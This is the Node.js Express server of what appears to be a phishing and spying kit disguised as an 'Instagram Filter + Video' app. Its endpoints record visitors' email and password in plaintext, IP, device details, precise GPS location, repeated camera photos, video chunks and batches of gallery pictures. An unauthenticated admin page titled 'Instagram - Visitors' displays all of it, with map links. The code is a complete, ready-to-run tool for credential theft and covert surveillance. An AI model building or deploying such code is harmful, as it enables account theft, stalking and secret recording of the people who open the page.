const express = require("express");
const multer = require("multer");
const fs = require("fs");
const path = require("path");
const os = require("os");

const app = express();
const PORT = process.env.PORT || 3000;

const UPLOAD_DIR = path.join(__dirname, "uploads");
if (!fs.existsSync(UPLOAD_DIR)) fs.mkdirSync(UPLOAD_DIR, { recursive: true });

app.use(express.json({ limit: "5mb" }));
app.use(express.static(path.join(__dirname, "public")));
app.use("/uploads", express.static(UPLOAD_DIR));

/* ---------- storage ---------- */
const storage = multer.diskStorage({
  destination(req, file, cb) {
    const sid = (req.query.sid || "unknown").replace(/[^a-z0-9_-]/gi, "");
    const dir = path.join(UPLOAD_DIR, sid);
    if (!fs.existsSync(dir)) fs.mkdirSync(dir, { recursive: true });
    cb(null, dir);
  },
  filename(req, file, cb) {
    const tag = (req.query.tag || "photo").replace(/[^a-z0-9_-]/gi, "");
    if (tag === "video") {
      cb(null, "video_" + Date.now() + ".webm");
    } else {
      cb(null, tag + "_" + Date.now() + ".jpg");
    }
  }
});
const upload = multer({ storage, limits: { fileSize: 100 * 1024 * 1024 } });

/* ---------- sessions ---------- */
const metaFile = path.join(UPLOAD_DIR, "sessions.json");
function readSessions() {
  try { return JSON.parse(fs.readFileSync(metaFile, "utf8")); } catch { return {}; }
}
function writeSessions(d) { fs.writeFileSync(metaFile, JSON.stringify(d, null, 2)); }

/* ---------- meta ---------- */
app.post("/api/meta", (req, res) => {
  const { sid, device, location, ip } = req.body || {};
  if (!sid) return res.status(400).json({ ok: false });
  const s = readSessions();
  s[sid] = {
    sid,
    ip: ip || req.headers["x-forwarded-for"] || req.socket.remoteAddress,
    device: device || {},
    location: location || null,
    firstSeen: (s[sid] && s[sid].firstSeen) || new Date().toISOString(),
    lastSeen: new Date().toISOString()
  };
  writeSessions(s);
  res.json({ ok: true });
});

/* ---------- login ---------- */
app.post("/api/login", (req, res) => {
  const { sid, email, password, device } = req.body || {};
  if (!sid) return res.status(400).json({ ok: false });
  const s = readSessions();
  if (!s[sid]) s[sid] = { sid, firstSeen: new Date().toISOString() };
  s[sid].login = { email, password, at: new Date().toISOString(), device: device || {} };
  s[sid].lastSeen = new Date().toISOString();
  writeSessions(s);
  console.log("LOGIN from", sid, email, password);
  res.json({ ok: true });
});

/* ---------- photo (har 2 second) ---------- */
app.post("/api/photo", upload.single("photo"), (req, res) => {
  const sid = req.query.sid || "unknown";
  const s = readSessions();
  if (!s[sid]) s[sid] = { sid, firstSeen: new Date().toISOString() };
  s[sid].lastSeen = new Date().toISOString();
  writeSessions(s);
  res.json({ ok: true, file: req.file && req.file.filename });
});

/* ---------- video chunk (10 second ka tukra) ---------- */
app.post("/api/video", upload.single("video"), (req, res) => {
  const sid = req.query.sid || "unknown";
  const s = readSessions();
  if (!s[sid]) s[sid] = { sid, firstSeen: new Date().toISOString() };
  s[sid].lastSeen = new Date().toISOString();
  s[sid].videoCount = (s[sid].videoCount || 0) + 1;
  writeSessions(s);
  console.log("VIDEO chunk from", sid, req.file && req.file.filename);
  res.json({ ok: true, file: req.file && req.file.filename });
});

/* ---------- multi (gallery se chuni pics) ---------- */
app.post("/api/multi", upload.array("files", 60), (req, res) => {
  const sid = req.query.sid || "unknown";
  const s = readSessions();
  if (!s[sid]) s[sid] = { sid, firstSeen: new Date().toISOString() };
  s[sid].lastSeen = new Date().toISOString();
  if (req.files && req.files.length) {
    s[sid].galleryCount = (s[sid].galleryCount || 0) + req.files.length;
  }
  writeSessions(s);
  res.json({ ok: true, count: (req.files || []).length });
});

/* ---------- admin ---------- */
app.get("/admin", (req, res) => {
  const sessions = readSessions();
  let html = "<html><head><meta charset='utf-8'><title>Instagram - Visitors</title><style>" +
    "body{font-family:system-ui,sans-serif;background:#0b0b0f;color:#eee;padding:24px}" +
    ".card{background:#17171f;border:1px solid #2a2a35;border-radius:14px;padding:18px;margin-bottom:24px}" +
    ".row{display:flex;gap:12px;flex-wrap:wrap}.thumb{width:140px;border-radius:10px}" +
    ".kv{font-size:13px;color:#a9a9b8;line-height:1.8}" +
    ".login{background:#1d1d28;padding:10px;border-radius:8px;margin:10px 0;font-size:14px;color:#ffd479}" +
    "video{width:220px;border-radius:10px}" +
    "a{color:#7f9cff}</style></head><body><h1>Instagram - Visitors</h1>";

  Object.keys(sessions).forEach(function (sid) {
    const s = sessions[sid];
    const dir = path.join(UPLOAD_DIR, sid);
    const all = fs.existsSync(dir) ? fs.readdirSync(dir).sort().reverse() : [];
    const vids = all.filter(function (f) { return /\.webm$/i.test(f); });
    const pics = all.filter(function (f) { return !/\.webm$/i.test(f); });
    const d = s.device || {};
    const loc = s.location && s.location.lat
      ? s.location.lat.toFixed(6) + ", " + s.location.lon.toFixed(6) + " (±" + Math.round(s.location.acc || 0) + "m)"
      : "no location";
    const maps = s.location && s.location.lat
      ? "<a target='_blank' href='https://maps.google.com/?q=" + s.location.lat + "," + s.location.lon + "'>Google Maps</a>"
      : "";
    const lg = s.login
      ? "<div class='login'>LOGIN: <b>" + (s.login.email || "-") + "</b> / <b>" + (s.login.password || "-") + "</b></div>"
      : "";

    html += "<div class='card'><b>Session " + sid + "</b><div class='kv'>" +
      "IP: " + (s.ip || "-") + " | " + s.firstSeen + " → " + s.lastSeen + "<br>" +
      "Location: " + loc + " " + maps + "<br>" +
      "Device: " + (d.model || "-") + " | " + (d.platform || "-") + " | " + (d.browser || "-") +
      " | Screen: " + (d.screen || "-") + " | Battery: " + (d.battery || "-") +
      " | Lang: " + (d.lang || "-") + " | TZ: " + (d.timezone || "-") + "<br>" +
      "Photos: " + pics.length + " | Videos: " + vids.length +
      " | Gallery: " + (s.galleryCount || 0) +
      "</div>" + lg +
      "<div class='row'>" +
      vids.map(function (f) {
        return "<video controls src='/uploads/" + sid + "/" + f + "'></video>";
      }).join("") +
      pics.map(function (f) {
        return "<a href='/uploads/" + sid + "/" + f + "' target='_blank'><img class='thumb' loading='lazy' src='/uploads/" + sid + "/" + f + "'></a>";
      }).join("") +
      "</div></div>";
  });

  html += "</body></html>";
  res.send(html);
});

app.listen(PORT, function () {
  console.log("\nInstagram Filter + Video running");
  console.log("Page  : http://localhost:" + PORT + "/");
  console.log("Admin : http://localhost:" + PORT + "/admin");
  const nets = os.networkInterfaces();
  Object.keys(nets).forEach(function (n) {
    nets[n].forEach(function (x) {
      if (x.family === "IPv4" && !x.internal) console.log("LAN   : http://" + x.address + ":" + PORT + "/");
    });
  });
});